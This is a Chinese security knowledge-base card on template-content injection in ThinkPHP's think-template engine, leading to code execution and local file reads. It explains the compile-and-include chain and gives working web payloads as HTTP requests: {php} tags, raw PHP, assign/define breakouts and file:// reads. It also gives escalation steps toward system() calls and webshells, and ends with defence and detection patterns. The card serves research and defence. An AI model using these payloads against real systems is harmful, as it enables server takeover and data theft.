---
id: web-php-framework-thinkphp-think-template-tag-content-injection-rce
title: think-template 模板内容注入：{php}/原生 PHP/内置与符号标签在编译阶段被拼成 PHP 语句写缓存并 include 执行
type: scenario
domain: web
path: web/php/framework
technique: think-template-tag-content-compile-injection-rce
description: 应用把用户可控字符串传给 think-template 的 Template::display() 作为模板内容时，模板引擎不转义标签参数，{php}、原生 <?php ?>、define/assign 等内置标签、include 标签与 :、~、+、- 符号标签都会被 parse 阶段拼接/替换成 PHP 语句，写入模板缓存文件后 include 执行，得到命令执行或任意文件读取。
tags:
- php
- thinkphp
- think-template
- template-injection
- rce
- taglib
- compile-cache
- code-concatenation
- display
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1170
  verified_at: '2026-12-13T16:04:26+08:00'
  notes: 已对照原文全文与全部53张图片核对 display 编译缓存 include 链 tagPhp tagDefine tagAssign tagUrl include 标签与符号标签拼接 伪协议限制 与图一致 未在本地复现
url: /docs/web/php/framework/web-php-framework-thinkphp-think-template-tag-content-injection-rce/
draft: false
kb_aliases:
- think-template 模板注入
- ThinkPHP 模板标签注入
- '{php} 标签命令执行'
- tagDefine tagAssign 拼接
- 符号标签注入
- think\Template display RCE
---

## 一句话结论

当业务代码把用户可控字符串作为"模板内容"传给 `think\Template::display()`（think-view/think-template 组件，TP6/8 可用）时，模板编译器会按标签语法把内容改写/拼接成 PHP 语句写入 runtime 模板缓存文件并 `include` 执行：`{php}...{/php}`、原生 `<?php ... ?>`、`{define}/{assign}` 等内置标签、`{include file=...}` 与 `{:...}` 这类符号标签均可直接命令执行，`{include file='file:///...'}` 还能读取任意本地文件。

## 原理

- **模板内容的编译执行模型**：`Template::display($content)` 先对 `$content` 取 md5 生成缓存文件名，未命中缓存时进入 `compiler()`：`parse()` 依次处理布局、include、内置标签库、普通标签，把结果拼成 PHP 源码，在头部加上 `<?php /*serialize(includeFile)*/ ?>` 后由 `storage->write()` 落盘，再由 `storage->read()` 中 `include` 执行。模板缓存文件本质是 PHP 代码文件，谁能影响其内容，谁就控制执行流。
- **`{php}{/php}` 内置标签**：`Cx::tagPhp($tag, $content)` 直接用 `'<?php ' . $content . ' ?>'` 包裹标签体，`{php}phpinfo(){/php}` 编译后就是 `<?php phpinfo() ?>`。
- **原生 PHP 标签直通**：内容中没有可识别标签时 `parse()` 原样返回；编译器只做少量空白/布局处理，`<?php phpinfo(); ?>` 或短标签 `<?phpinfo()?>` 会原样写进缓存文件，`include` 时执行。
- **内置标签参数拼接**：内置标签统一由 `TagLib` 用正则捕获属性后再调 `Cx::tagXxx()` 生成 PHP 片段，属性值基本不做转义。例如 `tagDefine` 拼 `<?php define('名', 值); ?>`，`tagAssign` 拼 `<?php $var = 值; ?>`，`tagUrl` 拼 `<?php echo url(...); ?>`。因此把闭合引号/分号塞进 `value` 即可跳出字符串执行任意代码（如 `{assign name="var" value="$_GET['2222'];phpinfo()" /}`）。
- **include 标签的特殊性**：`parseInclude` 用正则取 `file` 属性，先 `parseTemplateName/parseTemplateFile` 校验，再 `file_get_contents()` 读目标文件内容并把内容并入模板继续 parse——本地文件内容因此被当作模板源码二次编译，上传图片/任意文本中的 PHP 标签会随缓存文件执行；由于 `parseTemplateFile` 里是 `is_file()` 判断，`data://`、`php://input`、`php://filter` 等不落盘协议被挡，但 `file:///d:/1.txt` 这类 file 协议可通过并实现任意文件读取。
- **符号标签**：`parseTag` 对 `{:`、`{~`、`{+`、`{-` 等单字符前缀直接做字符串函数拼接，如 `{:url('user/profile');phpinfo()}` 编译为 `<?php echo url('user/profile');phpinfo(); ?>`，同样是代码注入面。
- **成立前提**：漏洞不在框架默认路由，而在应用把外部输入当模板内容/模板路径传给 `display()/fetch()`；模板缓存目录需可写（默认 runtime 下）。

## 触发条件

- 应用存在把 `$_GET/$_POST` 等用户输入直接传给 `\think\Template::display()`（或 `View::display` 内容参数、`fetch()` 内容参数）的调用点；模板内容可控。
- 模板缓存目录（runtime/temp）对 Web 进程可写，模板引擎未禁用 PHP 原生标签、未对模板内容做标签字符过滤。
- 攻击者能向模板内容注入模板语法（`{`、`}`、`<?php` 等），且输入未被业务层转义/白名单限制。
- 文件读取/图片模板变体要求目标文件真实存在于服务器（`is_file` 通过），或存在可上传文件的位置。

## 利用步骤

1. 探测：向可控点传入 `{php}phpinfo(){/php}` 或无标签的 `111<?php phpinfo(); ?>`，观察页面是否执行/回显 phpinfo，判断模板内容是否进入编译。
2. `{php}` 不可用时逐一试其它语法：`{define name="MY_DEFINE_NAME" value="'.phpinfo().'" /}`、`{assign name="var" value="$_GET['2222'];phpinfo()" /}`、`{:url('user/profile');phpinfo()}`。
3. 命令执行：把 payload 换成 `system($_GET[1])`、`file_put_contents('shell.php', ...)` 等；`{assign}`/`{define}` 注意保持标签闭合引号与属性格式合法。
4. 文件读取：`{include file='file:///etc/passwd' /}`（Windows 用 `file:///d:/1.txt`）会把文件内容当模板渲染输出；`data://`、`php://` 会被 `is_file` 拒绝。
5. 图片/上传文件当模板：先上传内容含 `<?php phpinfo(); ?>` 的图片，再让 `{include file='uploads/x.jpg' /}` 或 `fetch('uploads/x.jpg')` 指向它，编译缓存 include 后执行。
6. 记录验证结果后再替换为写 shell/反弹等进一步利用；模板缓存目录中出现与 payload 对应的新 php 文件。

## PoC

```php
// 存在漏洞的控制器写法（示意）：用户输入被当作模板内容
public function render($tpl = '') {
    $template = new \think\Template();
    $template->display($tpl);        // 或 fetch($tpl)
}
// 正常业务应改为固定模板 + assign 变量渲染
```

```http
GET /index.php/render?tpl={php}phpinfo(){/php} HTTP/1.1
GET /index.php/render?tpl=111<?php phpinfo(); ?> HTTP/1.1
GET /index.php/render?tpl={define name="MY_DEFINE_NAME" value="'.phpinfo().'" /} HTTP/1.1
GET /index.php/render?tpl={assign name="var" value="$_GET['2222'];phpinfo()" /} HTTP/1.1
GET /index.php/render?tpl={:url('user/profile');phpinfo()} HTTP/1.1
GET /index.php/render?tpl={include file='file:///d:/1.txt' /} HTTP/1.1
```

编译后的缓存文件形如 `<?php /*a:1:{s:11:"phpinfo.php";i:1724569132;}*/ ?><?php phpinfo() ?>`，随后被 `include` 执行。

## 变体与关联

- **版本/入口变体**：ThinkPHP 3.2 的 `show()/fetch()` 内容参数、ThinkCMF 的 `a=fetch&content=` 是同类"内容当模板"入口，见既有卡；本卡覆盖 TP6/8 think-template 组件的标签库拼接面。
- **fetch 路径变体**：控制 `fetch()` 的模板路径（而非内容）可读任意 file:// 文件、把上传图片当模板编译执行，并可用 `phar://` 触发反序列化，见本目录 fetch 模板路径卡。
- **关联卡片**：[[web-php-framework-thinkphp-view-display-template-source-injection]]（View::display 模板源注入与过滤器黑名单绕过，payload 面不同）、[[web-php-framework-thinkphp32-show-fetch-content-eval-rce]]（TP3.2 content eval/编译缓存路径）、[[web-php-framework-thinkcmf-fetch-content-rce]]（ThinkCMF 前台 fetch content）、[[web-php-framework-74cms-assign-resume-tpl-fetch-e-log-poison-include-rce]]（assign/fetch 链）。
- **边界**：模板内容经过标签字符过滤/转义、禁用了 `{php}` 与原生 PHP 标签（如模板配置禁用 php 标签）、缓存目录不可写、或输入只作为 `assign` 变量值输出（模板变量默认转义）时上述注入失效。

## 检测与防御

- **代码层**：禁止把用户输入作为 `display()/fetch()` 的模板内容或模板路径；模板必须使用固定文件，动态数据一律 `assign` 后以变量输出；关闭模板引擎的 PHP 原生标签与动态标签。
- **配置层**：模板缓存目录放在 Web 根外且 Web 进程只读模板源码；生产环境关闭模板内容字符串入口。
- **检测**：请求参数中出现 `{php}`、`{/php}`、`<?php`、`<?=`、`define`、`assign`、`{:url`、`file://` 等模板/代码特征；runtime 模板缓存目录新增与请求内容 md5 对应的 php 文件，且文件内含请求参数片段；Web 进程派生异常子进程。
- **响应**：清理模板缓存与 webshell，修复拼接点，升级 think-template/think-view 并复核全部模板内容入口。
